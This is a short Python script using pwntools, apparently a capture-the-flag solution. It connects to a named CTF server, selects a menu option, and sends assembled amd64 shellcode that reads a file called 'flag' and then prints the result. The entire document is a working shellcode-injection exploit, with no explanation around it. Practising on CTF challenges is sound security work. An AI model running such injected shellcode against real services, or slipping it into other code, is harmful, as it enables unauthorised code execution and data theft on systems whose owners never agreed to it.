from pwn import *

# Set architecture
context.arch = 'amd64' # important for generating the shellcode

# Connection details
HOST = 'svtctf.m0lecon.it'
PORT = 13455

# Establish connection
io = remote(HOST, PORT)

# Receive the banner/menu (receive multiple lines or until prompt)
print(io.recv(timeout=2).decode())

# Send option 4
io.sendline(b"4")

# Receive response
print(io.recv(timeout=2).decode())

# Generate shellcode
payload = asm(shellcraft.cat("flag") + shellcraft.exit(0))

# Send payload length
io.sendline(str(len(payload)).encode())

# Receive response
print(io.recv(timeout=2).decode())

# Send the shellcode (no extra newline needed)
io.send(payload)

# Receive all output including the flag
print(io.recvall(timeout=3).decode())

io.close()